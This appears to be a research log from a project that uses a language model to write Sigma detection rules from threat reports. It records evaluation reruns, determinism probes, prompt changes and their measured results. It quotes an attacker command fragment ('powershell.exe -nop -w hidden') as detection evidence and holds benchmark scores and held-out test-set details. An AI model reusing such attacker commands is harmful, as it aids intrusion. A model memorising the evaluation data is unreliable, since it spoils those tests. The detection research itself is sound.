  `BT26-02-RS.nss`, the patch password). Their strings are in 7 of the 20 April answers, all about these
  two vulnerabilities; the 15 April BeyondTrust chat holds the password before the attack-vector stage
  existed; on 22 April the model's output repeats Example B's sentence word for word (2 answers). The
  prompt was tuned on its test reports, so their rules improved without evidence for new reports. On
  September's 60 other reports these examples' text was in 10 of 60 attack-vector records (log
  2026-09-26).
- **April rules:** 56 rules, 54 complete, **7 with a log source SigmaHQ's rules use** (0 of 28 in the
  attack-vector pipeline, 16–23 April); `linux-windows`, the May analysis table's product cell, is in
  13 of the 20 answers. Same measure in September: held-out baseline v2 code 105/208 → final pipeline
  188/204 (same 60 reports); `c36_yaml60` 236/250.
- **Repeats:** BeyondTrust 5 runs → 5 different first-rule log sources (visits to the report page;
  auditd rules on the researchers' patch-diffing; then three WebSocket rules on three invented web log
  sources); SolarWinds 3 → 3; nginx-ui 4 → 3; Citrix 2 → 2; Follina 2 → 1, but the 12 April rules were
  both incomplete (condition outside `detection`) and tagged T1548.003. Not a clean variance measure:
  code and prompts changed between runs and the web search differed.
**Correction to the entry above ("The professor's feedback…"):** it called the 15 April AttackerKB rule
defect 8 (a URL routed to chat). That chat went through the pipeline and saved its stage results, so it
was not misrouted: the page's text never reached the stages, cause not recorded. CH6 §6.0c corrected.

---

## 2026-09-28 — May vs now rerun: the May code through today's harness, and the measurement plan (fixed before any run)

User: "rerun the may code on the same saved pages, several times each. Gather results". Pushed
`c0b689d` first (user).
**How the May code runs** (new, committed with this entry): `run_eval.py --code <checkout>` runs an
older version of the pipeline through today's harness. `eval/old_code_worker.py` imports the old code
in its own process (its `backend` package cannot sit next to today's); `eval/old_code.py` sends it one
case at a time with the case's saved pages and records its LLM calls here, so the row, the scorer,
resuming and stopping at a failed call are the harness's own. Every row now records which code ran
(`config.code`, `config.code_path`). Tests: `tests/test_old_code.py` (11). **Lapse:** the adapter's
first 9 tests were written before the code but not run until after it (the rule is: seen to fail
first). Checked instead by four planted bugs (calls not recorded; pages not restored; URL fragment
not stripped; a dead worker not counted as a failed call): each made a test fail; restored, all pass.
The two `run_config` tests were seen to fail first. Smoke: 2 cases (seed 7, a sample no run uses),
`2ec05f6` through the adapter, CITABLE; every stage's calls recorded, pages served from snapshots.
**What is today's in the May arm, and why (the rest is the May code unchanged — its prompts, stages,
review-and-retry loop, page extraction, no Change 9 id fix):**
- the LLM client and call recording: same model and server, with Change 24's output limit (without it
  an unbounded answer hangs the run — held-out run 2 stopped this way six times);
- the saved pages and web search off, as every run since September;
- routing: bare-URL input goes straight to rule generation, as today (Change 8); the May classifier
  sent about half of such inputs to chat (defect 8) — that failure is already measured and is left out
  so the arms compare rules;
- the retrieval index is today's (rebuilt in September, `d9d9e3f`: valid YAML examples, all
  platforms); the May index no longer exists.
**Not answered by this run:** Gemini vs qwen (the key was deleted), April's web-search results, the
May index, defect 8's routing.
**Found while preparing:** the review prompt, unchanged since May and in use today, still carries one
example taken from the Citrix report (`/metadata/samlidp/asdf`). Not changed now (no pipeline change
before or during a run); added to the plan's Inbox.

### Measurement plan (fixed before any run)
- **Cases:** the 60 held-out cases (`eval/manifest_heldout.jsonl`, no `--sample`), frozen pages,
  `--no-web-enrich`. Held-out because no version's prompts were written from them (the tuning 60 were
  used to develop `main`'s changes).
- **Arms, k = 3 runs each:** May = `2ec05f6` via `--code ../SigmaAssistant-may`, arms
  `may_heldout_r1..3`; main = the commit of this entry, arms `main_heldout_r1..3`. Files
  `eval/results/{may,main}_heldout_r{1,2,3}.jsonl`. Both arms from one frozen checkout of this commit
  (data linked in). Rounds: May r and main r run at the same time (same server load), r = 1, 2, 3, each
  under `run_resilient.py`. More rounds, if ever added, are a separate labelled addition.
- **Nobody reads rows or scores until all six runs finish** (progress lines only).
- **Primary** (`eval/compare_arms.py`, committed with this entry, 7 tests seen to fail first): per
  case, the mean over its 3 runs; main − May, paired over the cases every run of both arms has,
  bootstrap 95% CI (10,000 resamples, seed 0) of: **S3u** and **S5u**, the log source and detection-field
  F1 **as the user gets them** — a first rule that does not parse counts as wrong (0). Chosen over the
  usual convention because the May code lacks Change 9, so some of its rules will not parse (defect 10)
  and leaving them out would flatter it.
- **Consistency (primary for the professor's question):** cases whose 3 runs chose the same first-rule
  log source, per arm; exact McNemar between the arms.
- **Secondary:** S1, S3, S4, S5 (the harness's convention), rules, seconds, tokens per case; S3 right in
  every run / wrong in every run / mixed; per pair of runs of one arm, cases concluded differently at the
  attack-vector stage, the analysis, the first rule's log source; rules with a log source SigmaHQ's rules
  use (`old_sessions.py --results`, per run). The 2 contamination-flagged held-out cases are listed with
  their values (descriptive).
- **Failures:** an infrastructure failure stops and resumes. A case that stops one run three times is
  removed from that run by a documented manual step and so drops out of every comparison (the tool
  compares only cases every run has). An answer cut at the output limit is a scored failure, in both
  arms (same client).
- **Reading, fixed now:** a CI above 0 on S3u or S5u = the code and prompt changes since May make better
  rules on unseen reports with the same model; a CI containing 0 = no detectable difference from code
  and prompts, and the May-vs-now difference rests on what this run cannot test (model, web search, the
  prompts' tuning on the demo reports) and on run-to-run variance.

### The rerun started; a presentation begun; one correction
The six runs started 2026-09-29 00:04 as three rounds (May r and main r side by side, from the frozen
checkout `../SigmaAssistant-rerun` at `8f6a91c`; preflight passed: tunnel, model, 262,144-token server
context, tests, smoke CITABLE). A slide deck for the professor (user: "lets make a presentation on
this") holds the reconstruction and the rerun's design; the results slides wait for the six runs.
**Correction to `thesis/MAY_VS_NOW_NOTES.md` §1:** the May review stage checked rules with hand-written
YAML checks, not pySigma; pySigma validation arrived on 2026-08-06 (`a1c4f37`). Found while checking
the slides against the code.

---

## 2026-09-29 — May vs now rerun: results (as pre-registered)

**Runs:** six, all 60 of 60 rows, all **CITABLE**, no stop or relaunch in any (rounds 00:04–04:41,
04:41–09:50, 09:50–14:01; each run 240–309 min). Every call went to qwen3-coder:30b (`old_sessions.py
--results`). Files: `eval/results/{may,main}_heldout_r{1,2,3}.jsonl`. No row or score was read before all
six finished. Analysis: `eval/compare_arms.py --a may_heldout_r{1,2,3} --b main_heldout_r{1,2,3}`
(committed; this entry adds its listing of the flagged cases and a two-significant-figure p, 2 tests seen
to fail first — output formatting only, no measure changed). 60 cases in every run of both arms.
**Primary** (case = mean of its 3 runs; main − May, paired, bootstrap 95% CI):
| Measure | May code | main | main − May |
|---|---|---|---|
| **S3u** log source right, as the user gets it (n = 60) | 0.072 | 0.439 | **+0.367 [+0.250, +0.489]** |
| **S5u** detection-field F1, as the user gets it (n = 60) | 0.171 | 0.330 | **+0.158 [+0.096, +0.222]** |
| **Same first-rule log source in all 3 runs** (n = 60) | **18** | **43** | only May 4, only main 29; exact McNemar **p = 1.1e-05** |
**Secondary:** S1 0.711 → 0.950 (+0.239 [+0.167, +0.317]); S3 (convention) 0.104 → 0.452, n = 56; S4
0.217 → 0.224 (+0.007 [−0.065, +0.080], n = 42 — no difference); S5 (convention) 0.249 → 0.347 (+0.098
[+0.034, +0.163], n = 56); rules per case 3.13 → 3.62; seconds 275 → 279 (no difference); tokens 36,565 →
56,516 per case. S3 right in every run / wrong in every run / mixed: May 2 / 52 / 6, main 23 / 30 / 7.
Per pair of runs of one arm, cases concluded differently at the attack-vector stage / the analysis / the
first rule's log source: **May 2.0 / 9.0 / 32.3, main 3.3 / 6.0 / 13.3** (of 60). Rules with a log source
SigmaHQ's rules use: May 81/178, 80/192, 92/193; main 207/217, 202/217, 202/217. The 2 contamination-flagged
cases: S3u 0 in both arms; S5u May 0.00/0.00, main 0.00/0.11 — they do not carry the result.
**Reading, as fixed before the runs:** both primary CIs lie above 0 — **with the same model and the same
pages, today's code and prompts write better rules on unseen reports than the May code**, and far more
consistently. With qwen writing its rules, the May code is below the chance baseline on the log source
(0.072 vs the null 0.173) and 29% of its first rules do not parse (S1 0.711).
**What this does not say:** the May system's rules were written by Gemini 2.5 Flash, with web search; this
rerun gives the May code qwen for every stage, today's retrieval index and today's routing. So it measures
the code and prompts, not the May system as it ran. `[UNMEASURED]` Gemini's contribution.
**Interpretation (not a test):** in the May code the runs agree up to the analysis and part at the rule
writer (32.3 of 60 per pair); in `main` the rule writer diverges in 13.3 — consistent with Change 26 tying the
first rule to the analysis's recommendation, and with SigmaHQ's table (Changes 28–29) narrowing its choices.
**Post-hoc observation:** in `main` the attack-vector stage concluded differently in 3.3 of 60 per pair of
runs; the September A/A comparison found 12 of 60 (runs a day apart, sequential; these ran concurrently). Not
a test; P-B (the source of temperature-0 variation) would have to settle it.

---

## 2026-09-29 — P-B: is temperature 0 repeatable? The probe and its plan (fixed before any call)

User (choosing the next step): the variance probe (plan P-B). Everything else from this session is kept
(user: "I want to keep all of what we did") — both checkouts, all result files, both decks.
**Why:** two runs of identical code on identical pages concluded differently at the attack-vector stage
(temperature 0) in 12 of 60 cases (log 2026-09-28); in the May rerun, today's code did so in 3.3 of 60
per pair of runs (concurrent runs). Is the model's answer at temperature 0 repeatable, and what breaks it?
**Tool:** `eval/probe_determinism.py` (tests first, 5, seen to fail): for each case it captures the exact
attack-vector prompt (saved pages; the PoC stage run once; the stage stopped at its model call), then
sends that same prompt again and again. Every request is exactly the pipeline's (a test holds it to
`OllamaLLMClient.generate`'s), plus a seed where a condition says so. Identical prompts are sent once.
**Plan:**
- *Cases:* the 6 whose two September runs first diverged at the attack-vector stage
  (`list_disagreements.py`: 20c6ed1c, 36222790, 92389a99, ad0960eb, ad7085ac, 32b5db62; tuning cases, no
  scoring).
- *Conditions per prompt:* one at a time ×5 (as the pipeline sends it); one at a time with seed 42 ×5; 4 at
  once (no seed); 4 at once with seed 42. Output: `eval/results/determinism_probe.jsonl`.
- *Measures:* per case and condition, the number of different answers (exact text) and of different
  `primary_telemetry` labels (what the log source follows).
- *Reading, fixed now:* (a) one-at-a-time answers identical but at-once answers differ → the variation
  comes from concurrent requests (server batching); (b) one-at-a-time answers differ and the seed makes
  them identical → a seed in the client is a candidate change (one line, then measured); (c) neither →
  not fixable from the client, and the pipeline has to live with it by design (P-C, self-consistency).
- *Limits:* other users' load on the shared server is not observed (each call's time is recorded); ≤ 6
  prompts × 18 calls is descriptive, not a test.

### P-B results — the first request of a prompt answers differently; every repeat is identical
The probe ran 19:12–19:25 (no errors; `eval/results/determinism_probe.jsonl`, 96 rows). `ad0960eb` sends the
same prompt as `92389a99`, so 5 distinct prompts, 18 requests each.
**By the plan's table** every prompt gave 2 different answers in "one at a time" and 1 in every other
condition, and 1 telemetry label everywhere — which reads as case (b), "the seed makes them identical".
**That reading is wrong, and the design is why:** the conditions always ran in the same order, so the
seed conditions always came after the first request. In time order (`probe_determinism.py --report`,
added after the probe — `order_effects`, `served_in_turn`, 2 tests seen to fail first):
- **5 of 5 prompts: the first request's answer was never given again; all 17 later answers were identical**
  — with or without the seed, one at a time or sent at once. The first requests were also slower (e.g.
  14.4 s vs 6.4 s) and longer (481 vs 457 tokens).
- **10 of 10 batches sent at once were answered one after another** (times ≈ 1×, 2×, 3×, 4× a single
  request): the server queues requests; nothing was processed together, so batching was not tested and is
  not a factor on this server as configured.
- The stage's `primary_telemetry` label was the same in all 18 answers of every prompt: the first answer
  differed in wording, not in the label the log source follows (these 5 prompts).
**Design flaw, disclosed:** the order of conditions was fixed, so the seed was confounded with "not the
first request". The seed's effect is therefore unmeasured; the repeats show it is not needed for
repeatability once a prompt has been seen.
**Reading:** at temperature 0 the model is repeatable **for a prompt the server has just processed**; the
first time a prompt arrives it can answer differently. `[UNMEASURED]` Likely mechanism: the server reuses
the already-processed prompt on a repeat (prompt caching), and computing it fresh vs reusing it gives
slightly different numbers, enough to change a near-tie between words. In a pipeline run every prompt is
new, so its answer may depend on what the server processed just before — the previous case's prompt
(they share the long instruction part) or another user's request — which would explain why two runs of
identical code differ. Not tested yet.
**Next, proposed (P-B follow-up):** alternate between prompts so that every request is a first one — are
first answers repeatable among themselves, and does what came before change them? If the answer depends
only on the prompt when it is sent fresh or only when warm, a fix is possible (e.g. a warm-up request
before the real one); if it depends on what came before, the pipeline has to live with it (P-C).

### P-B follow-up: is a first-time answer repeatable, and does what came before change it? (plan fixed before any call)
User: "run the follow-up test … we are doing research so is very important for us to understand all of
this". Pushed `e137d30` first (user). `probe_determinism.py --follow-up` (tests first: 4 new, seen to fail):
the same 6 cases' attack-vector prompts, recaptured (a prompt can differ from the first probe's if the PoC
stage answers differently at capture; each prompt's hash is recorded and compared). One request at a time,
in a fixed, recorded order (`follow_up_schedule`, 95 requests): the questions in a **rotation** ×4 (each
always after the same other question); the **reversed** rotation ×2 (after a different one); each **after
an unrelated question** ×2 ("Reply with the single word OK.", no shared text); and each **asked twice in a
row** after its rotation neighbour, its reversed neighbour and the unrelated question. Each answer records
the question sent just before it. The report text starts at character 892 of this prompt: two different
questions share only the instruction before it (and the JSON system message).
**Measures, per question** (`follow_up_analysis`): first-time asks — different answers overall, and the
most different answers after one and the same preceding question; asked again right away — different
answers across the three contexts; telemetry labels; whether the asked-again answer equals the first
probe's repeats of a byte-identical prompt (`same_as_first_probe`).
**Reading, fixed now:** (i) one first-time answer per question whatever came before → first-time answers
are repeatable; the first probe's difference was first-time vs repeat only. (ii) one answer after the same
preceding question but different answers after different ones → **the answer depends on what the server
processed just before** — which would explain why two runs of identical code differ. (iii) different
first-time answers even after the same question → something else varies (other users' requests are not
observed). Separately, (iv) asked-again answers identical across all three contexts (and equal to the first
probe's) → **a warm-up request (ask twice, keep the second) would make answers repeatable** — a candidate
pipeline change, to be measured on its own; otherwise the pipeline lives with it (P-C). 5 questions:
descriptive, not a test.

### P-B follow-up results — stable for hours, not across days; asking twice gives false agreement
Ran after the plan above; 95 requests, 0 errors (`eval/results/determinism_followup.jsonl`). Prompt hashes:
3 of 5 questions byte-identical to the first probe's; **2 changed** (`ad7085ac`, `32b5db62`) because the
PoC stage — also temperature 0 — answered differently at capture. `probe_determinism.py --report
--follow-up` and `--labels` (the latter added after the run, `todays_labels`, 1 test seen to fail first):
| Question | first-time asks | different | most different after one and the same question | asked again | different | same as first probe |
|---|---|---|---|---|---|---|
| 20c6ed1c | 12 | 2 | 1 | 4 | 1 | no |
| 36222790 | 12 | 2 | 2 | 4 | 1 | no |
| 92389a99 | 12 | 2 | 2 | 4 | 1 | no |
| ad7085ac | 12 | 3 | 3 | 4 | 1 | (prompt changed) |
| 32b5db62 | 11 | 2 | 2 | 5 | 1 | (prompt changed) |
- **Asked again right away: one answer per question, whatever came before** (5 of 5).
- **First-time answers differ in wording even after one and the same preceding question** (4 of 5): what
  came just before does not explain it — reading (iii); other users' requests, queued with ours, are not
  observed.
- **The asked-again answer is not the one from a few hours earlier** (3 of 3 comparable): a warm-up request
  would not make answers repeatable over time — by the plan's reading, the pipeline has to live with it (P-C).
- **The label the log source follows: one per question over all 34 answers today** (5 of 5, both probes). But
  the two September runs, a day apart, gave **different labels for byte-identical prompts** (the no-PoC
  reports — the prompt depends only on the saved page): `20c6ed1c` other / webserver_access_log,
  `36222790` file_event / process_creation, `92389a99` process_creation / file_event; today's label is one
  of the two in each. So the wording varies from ask to ask, the label holds for hours, and **between
  sessions a day apart the label itself changed**. `[UNMEASURED]` why: the server's state over time (model
  reloads, other users' work on the same GPU), not tested.
- **Upstream too:** the PoC stage changed its answer between the two probes for 2 of 5 reports, which
  changes the attack-vector prompt itself.
**What it means.** (1) Temperature 0 does not make this server repeatable: not by a seed (no effect seen),
not by a warm-up (fails across hours); run-to-run variation is a property of the deployment the pipeline
must be designed for. (2) **For self-consistency (P-C): asking the same question again in a row returns the
same answer — agreement that means nothing.** Votes must come from independent samples (a temperature above
0, reworded prompts, or asks far apart in time), and the design must say which. (3) Every result stays a
rate over runs; a single example is one sample.

---

## 2026-09-29 — Better log-source picks (user): the diagnosis, and Change 37 (unreadable answers)

User: "lets work on better log-source picks" (roadmap R7). **Diagnosis on the 60 tuning cases only** — the
held-out cases are not looked at case by case, so they stay usable for confirmation (the May lesson).
Three recent runs of today's analysis code on them (`p2g_shared60`, `oracle_ls60_unreviewed`,
`c36_yaml60`). `compare_suggestions.py`: the analysis stage's top pick = the gold log source in 23 / 26 of 60;
by the gold's form: service-defined 0 of 5, web 6–9 of 12, other categories 17 of 43; **no pick at all in 2–4
of 60**; a pick without a category (the product + service form) **0 of 60 in every run**.
**Wrong, or just different?** New `eval/alternative_logsources.py` (tests first, 4, seen to fail; post-hoc,
descriptive): a pick that is not the gold's may match another human-written SigmaHQ rule for the same report
(a rule citing one of the case's input URLs; a URL cited by more than 5 rules links nothing). Emerging-threats
rules: 27 of 60 cases have another rule for the same report. Per run — gold 23 / 26 / 26; **another human rule
9 / 5 / 5; neither 26 / 25 / 25**; no pick 2 / 4 / 4. So about 25 of 60 picks match no human rule for the
report: the real room. Patterns among them: host reports whose gold targets a specific trace (a dropped file,
a registry key, a DNS query, a PowerShell script block, a remote thread) picked as `process_creation`; exploit
reports whose gold detects the host after the break-in picked as `webserver`; network C2 gold (proxy, DNS,
firewall) picked as host; service-defined logs (Windows Security, FortiOS, Zeek) never picked. The stage gives
confidence 0.95 on nearly every pick, right or wrong: its self-reported confidence carries no signal.
**The no-pick cases** are unreadable answers: the run logs show `[analysis] Combined analysis failed: Invalid
\escape` 6 times and the 16,384-token output limit on 3 attempts 2 times — the analysis-stage twin of defect 5
(Change 36 fixed it for generation only).
**Change 37 — repair stray backslashes, then read** (`base_stage.parse_json`, all JSON stages; tests first, 8,
seen to fail). Only after `json.loads` has failed on an escape: every backslash is doubled except `\"`, `\\`,
`\/` and a real `\uXXXX`. A first version kept `\b \f \n \r \t` as escapes; its own test showed `C:\Users\bob`
turning `\b` into a control character, so in an answer that already failed on a stray backslash those are
read as a path's backslash too. An answer that parses is untouched (by construction; a test holds it).
**Measure, fixed before any call** (`eval/probe_json_repair.py`, 3 tests seen to fail): the 60 tuning cases
(seed 0) through the pipeline's own analysis path (`analyse_for_review`: preprocessing, PoC, attack vector,
analysis; saved pages; no web search); every PoC, attack-vector and analysis answer is captured and **read twice
— with the reader before Change 37 and with today's** — so the comparison is on identical answers. Primary: per
stage, answers unreadable before vs now. Also: cases with no log-source suggestion (earlier runs: 2–4 of 60,
descriptive), and the repaired values listed for a check that they read as written. The output limit is not
this change's (2 of the 8 failures). A full run's S3 effect is expected small (≤ 4 cases per run gain a pick)
and will show in the next measured run.

### Change 37 measured — no answer needed the repair in this run
`eval/probe_json_repair.py` on the 60 tuning cases (`eval/results/json_repair_probe.jsonl`, 60 rows, no
crash). Answers read with the old reader / today's: PoC 33 answers, unreadable 0 / 0; attack vector 60, 1 / 1;
analysis 59, 0 / 0; **repaired: 0 of 152**. Cases with no log-source suggestion: 1. **The stray-backslash
failure did not occur in this run**; in the three earlier runs the run logs show it 6 times in the analysis
stage (a `grep` of the gitignored logs, not a committed tool). It comes and goes between runs, like the
answers themselves (P-B). The fix stays (it is correct by its tests and cannot change a readable answer), but
**its benefit is unmeasured here: 0 cases to repair**.
The two failures left are other kinds: `9a2d8b3e`'s analysis answer ran into the 16,384-token output limit
on all 3 attempts — the same in 2 of the 3 earlier runs (plan Inbox item 7, "shorter analysis answer");
`47a1658b`'s attack-vector answer was broken JSON of another kind (`Expecting ',' delimiter`), which the repair
rightly leaves alone.

---

## 2026-09-29 — Change 38 (v1): the analysis ranks log sources by their evidence; a second confirmation set

User: "Do it" (the plan: build and test the change, show the wording, then runs on fresh reports).
**Confirmation set 2:** `eval/manifest_confirm2.jsonl`, drawn once by `draw_heldout.py --out … --exclude
<scratch smoke files>` (new `draw()`, `--out`, `--exclude`; 1 test seen to fail first): 60 of the 182 corpus
cases in no result file (and not in the scratch-folder smoke runs), stratified, seed 0 — process_creation 25,
webserver 10, file_event 8, no category (service-defined) 7, registry_set 3, proxy 3, image_load 2, ps_script
1, registry_event 1. No overlap with the tuning or the first held-out set. Not looked at beyond the categories.
**Measure added:** `compare_arms.py --manifest` scores the analysis stage's top pick — **P** (= the gold) and
**Pany** (= the gold or another human rule for the same report, `alternative_logsources`), no pick = wrong; and
counts answers with no pick (2 tests seen to fail first). On two tuning runs it reproduces the earlier counts
(P 0.383 / 0.433 = 23 / 26 of 60).
**Change 38 v1** (`COMBINED_ANALYSIS`, part 3 only; tests first, 7, 4 seen to fail — the other 3 hold what must
stay true): the instruction "Determine the best Sigma log sources for detecting this attack" becomes: recommend
the log sources that would record the attack's **most specific evidence**; first look at what the text gives
to detect on (commands and processes, files, registry keys and values, network destinations, script contents,
events a specific log records — often by an event ID, or a product's or appliance's own log); name that
evidence for each suggestion; put first the log source whose evidence a rule could match with the **fewest
false positives**, whichever form it takes; a log source that records none of the text's evidence is not a
suggestion. New field `evidence` (at most 5 strings from the text); the example's evidence is placeholders only.
The instruction names no log source (a test holds it: no steer towards or away from a category). The user's
uncommitted comments in `prompts.py` were set aside with `git stash` for this commit and put back after.
**Smoke** (2 tuning cases, not the confirmation set): the new field was written in every suggestion; answers
readable and short (2,511 and 1,205 tokens) — **but both top picks stayed `process_creation`**: Operation
Triangulation listed its C2 domains as evidence yet ranked them third (and gave an iOS campaign `windows`);
Kapeka's scheduled task stayed a process start. Two cases say nothing about a rate, but they warn.
**Development check before the confirmation (tuning set only):** one full run of the 60 tuning cases (seed 0)
with Change 38, compared with the three earlier runs of today's analysis on the same cases (`compare_arms.py
--manifest`: P, Pany; descriptive — run-to-run variation alone moves P by up to 5 of 60). If the picks barely
move, the wording is revised on the tuning set and checked again; the confirmation set is run only once the
wording is final, with its plan fixed in this log first.

### Change 38 v1, development check (tuning set): the picks do not move
`c38v1_tuning60.jsonl` (frozen checkout of `adc6c6a`; 60 of 60, CITABLE, 200.9 min, no stop). Against the three
earlier runs of today's analysis on the same cases (`compare_arms.py --manifest`): **P 25 of 60 (0.417) vs 23 /
26 / 26; Pany 0.567 vs 0.533 / 0.517 / 0.517; no pick 2 vs 2 / 4 / 4** — inside run-to-run variation. Top picks:
`process_creation` 36 (c36: 32), `webserver` 17 (18), `registry_set` 3, `file_event` 1, `network_connection` 1;
no product+service pick. Every suggestion carried `evidence` (237 of 237).
**Why (descriptive, tuning set):** the evidence is found but the ranking ignores it. In 12 cases the gold's
category is in the list below the top (rank 2–5), often with far more specific evidence than the top pick — e.g.
`e94486ea`: top `process_creation` with `powershell.exe -nop -w hidden`, `spoolsv.exe`; rank 2 `file_event`
with the full path of the dropped `user.exe`; `71c432c4`: top `process_creation` with `sqlservr.exe`, `gup.exe`;
rank 5 `ps_script` with the script names. The model writes its suggestions in its habitual order: it commits
to the first before it has laid out all the evidence.
**Next, v2 (tuning set):** the evidence first — an inventory of the text's evidence, each item with the log
source that records it and whether it is specific to the attack or also common in normal activity — written
before the suggestions in the answer, which are then ranked from it. Iteration count on the tuning set so far:
1 (disclosed as a researcher degree of freedom; the confirmation set is untouched).

### Change 38 v2 (tuning set, iteration 2): the evidence first — found and judged well, but not used to rank
v2 (tests first, 6 new, seen to fail; one v2 test's phrase then updated to the refined definition): the answer
lists `evidence_inventory` **before** the suggestions — each item with the log source from the tables that
records it and `specific`; the suggestions are "ranked from the inventory"; the inventory is saved in every row
(`stage_analysis`, `_pipeline_metadata`, `DIAGNOSIS_FIELDS`). Refined after a 2-case smoke (the inventory had
followed the prompt's own list order, processes first, and marked every item specific, standard Apple
processes included): the inventory is written **in the order it appears in the text**, and `specific` is true
**only when a defender could search for the exact value and expect no hits from normal activity — false for a
standard program even if the attacker used it**; rank by the log source recording the most items marked
specific. Tests 641 pass.
**Smoke (Operation Triangulation, tuning):** the labels are now calibrated — the Apple system processes false,
all 15 attacker domains true (21 of 27 items true) — **but the top pick is still `process_creation` (1 specific
item) over `network_connection` (15)**; the inventory also ignored its 15-item limit (27). Kapeka (first v2
smoke): the inventory found event 4698 in the Security log (the gold's log source) but no suggestion used it.
**Finding:** the model finds the evidence and, with a strict definition, judges its specificity well, but does
not rank by its own judgements within one long answer. More wording in the same answer is unlikely to change
that; no development run of v2 was started. Decision for the user: a separate short ranking step by the model
(it compares the log sources' evidence on its own), code sorting by the model's own labels, or stopping here.
Iterations on the tuning set so far: 2. The confirmation set is untouched.

### Change 38 v3 (tuning set, iteration 3): a separate ranking step
User (2026-09-30, choosing between a separate model step, code sorting by the model's labels, or stopping):
**"Separate AI step"**. New `LogSourceRankingStage` (`stage_logsource_ranking.py`, stage name
`logsource_ranking`), called by the analysis stage after its answer: a short prompt (`LOGSOURCE_RANKING`)
shows only the candidate log sources with their evidence and the evidence inventory with its `specific` marks,
and asks for one thing — an order, first the log source a rule could use with the fewest false positives
(specific evidence outweighs any amount of evidence normal activity also produces); it may add a log source the
evidence names but no candidate uses. **The model decides; code only checks:** an added log source must be one
SigmaHQ's rules use (Sigma's service convention, then `on_table`), every earlier suggestion is kept (one left out
goes to the end), a failed call leaves the analysis's order. Recorded in every row (`logsource_ranking`: before,
after, changed_top, added, dropped, reason, error). Tests first (9, seen to fail; two phrase checks then
collapsed whitespace); 650 pass.
**Smoke (2 tuning cases):** Operation Triangulation — the ranker moved `network_connection` (the 15 attacker
domains) above `process_creation` (364 tokens); Kapeka — kept `process_creation`, citing the malware's own path.
But Triangulation's **first rule was still written on `process_creation`**: the rule writer departed from the
new recommendation (defect 11's pattern). The development run measures both the pick (P) and the rule (S3u).
**Development run (tuning set):** one full run of the 60 tuning cases with v3, from a frozen checkout of this
commit, compared with v1's run and the three earlier runs (`compare_arms.py --manifest`; descriptive).

### Change 38 v3, development run (tuning set): the picks get worse
`c38v3_tuning60.jsonl` (frozen checkout of `efbef51`; 60 of 60, 0 errors, verdict CITABLE). Started 2026-09-30,
stopped by the user before any row (going offline), restarted 2026-10-02 after preflight passed (Ollama 0.34.1,
unchanged; 650 tests; smoke CITABLE). **Stopped again at 19 rows by the desktop app's new 2-hour limit on
background jobs** (first seen this day; a 201-min run on 09-30 had not been stopped); resumed from row 20 in the
user's own terminal (row 20 checked: a new case, no repeats). Slower than v1 (below); the cause is not measured
(the extra ranking call is one part; the Spark is shared, 9 users logged in at the time).
**Against the three earlier runs** (`compare_arms.py --manifest`; one v3 run vs three; tuning set, descriptive):
**P 22 of 60 (0.367)** vs 23 / 26 / 26 (v1: 25); Pany 0.483 vs mean 0.522 (v1: 0.567); no pick 3 of 60 (vs 10 of
180). **S3u 19 of 60 (0.317)** vs 22 / 26 / 26 (v1: 24); paired against the three, S3u −0.094 95% CI [−0.183,
−0.017], S5u −0.074 [−0.150, −0.006]; S1 0.933 vs 0.922. v3 is the lowest of the five runs on P and on S3u.
(Consistency is not comparable: one v3 run is trivially "the same in every run".)
**The ranking step itself, on the same answers** (new `eval/ranking_effect.py`, tests first, 5, seen to fail —
the analysis's own order is in each row's record, so this is free of run-to-run variation): the step ran in 57
of 60 (3 had no suggestion), failed in 0, added a log source in 2, had an addition refused by code in 13. **It
changed the top pick in 17 of 57: 3 to the gold, 6 away from it (5 to neither, 1 to another human rule's), 1 from
another human rule's to neither, 7 between two wrong ones. P before the step 25 of 60, after 22; Pany 32 → 29.**
8 of the 17 new top picks are `file_event` (exact paths and hashes are "specific"); none of those 8 reports' gold
rules uses `file_event` (3 use `process_creation`; `ranking_effect.py --list`). Where the top changed, the first
rule followed the new top in 7, the old top in 7, other in 3 (defect 11's pattern). Time per case (mean
`elapsed_s`, `compare_arms.py`): v3 463.5 s, v1 200.9 s.
**Reading:** "fewest false positives" is a defensible criterion, but it is not how SigmaHQ's authors chose the log
source for these reports; ranking by it moved the picks away from the human rules more often than towards them.
Together with v1 (no movement) and v2 (evidence judged well, not used), Change 38 does not improve the picks
after three iterations on the tuning set. Per the plan, the confirmation set is **not run** (it was reserved for
a version that moved the picks); it stays unused. Decision for the user: remove Change 38, try again, or keep it.

---

## 2026-10-03 — Change 38 removed; Change 37 kept

User (after the v3 result above): **"remove Change 38, keep Change 37"**. The pipeline goes back to its
pre-Change-38 state (`ffeff82`): the analysis prompt's earlier log-source instruction ("Determine the best Sigma
log sources for detecting this attack"), no evidence inventory, no ranking step (`stage_logsource_ranking.py`
and the `LOGSOURCE_RANKING` prompt deleted), one model call in the analysis stage, and the two diagnosis fields
taken out of `run_eval.DIAGNOSIS_FIELDS`. Checked: all 13 prompt strings equal `ffeff82`'s; `backend/` and
`run_eval.py` differ from `ffeff82` only by the author's four section-header comments (`ad32dc8`). Change 37
(`repair_json_escapes`) stays. Tests first (`test_change38_removed.py`, 4: 3 seen to fail, the Change 37 one
holds what must stay true); the 22 tests of the removed code are deleted with it (in history at `efbef51`);
638 pass (`pytest tests`).
**Kept, because they measure rather than change the pipeline:** P / Pany in `compare_arms.py --manifest`,
`alternative_logsources.py`, `draw_heldout.py --out/--exclude`, `ranking_effect.py` (reads saved rows), and
**confirmation set 2** (`eval/manifest_confirm2.jsonl`), still unused — available to a later change.
**For the thesis (negative result):** three iterations of one idea on the tuning set — ask the model to rank log
sources by how specific their evidence is — none moved the top pick towards the human rules (v1 P 25 vs 23–26;
v2 judged the evidence well but did not rank by it; v3's separate ranking step: P 25 → 22 on the same answers,
S3u 19 of 60, the lowest of five runs). The model's notion of the most specific evidence (an exact file path or
hash) is not how SigmaHQ's authors chose these reports' log sources. Tuning-set iterations are disclosed as a
researcher degree of freedom; the confirmation set was never run on any version of Change 38.

---

## 2026-10-03 — P-C self-consistency: tool built, piloted on 2 tuning cases, shelved (user)

User: "lets do option 1" (P-C: the analysis answers the same input k times at a sampling temperature; the log
source most answers put first is the vote, how many agree is the confidence; disagreeing reports would go to the
analyst). New `eval/probe_self_consistency.py` (tests first, 11, seen to fail): the stages before the analysis
run once; the analysis then answers that identical input once at temperature 0 and k = 5 times at 0.7 (the
server's own default for the model: `ollama show` gives temperature 0.7, top_p 0.8, top_k 20, repeat_penalty
1.05; the client sets only the temperature). Measures built in: the vote vs the single answer (exact McNemar),
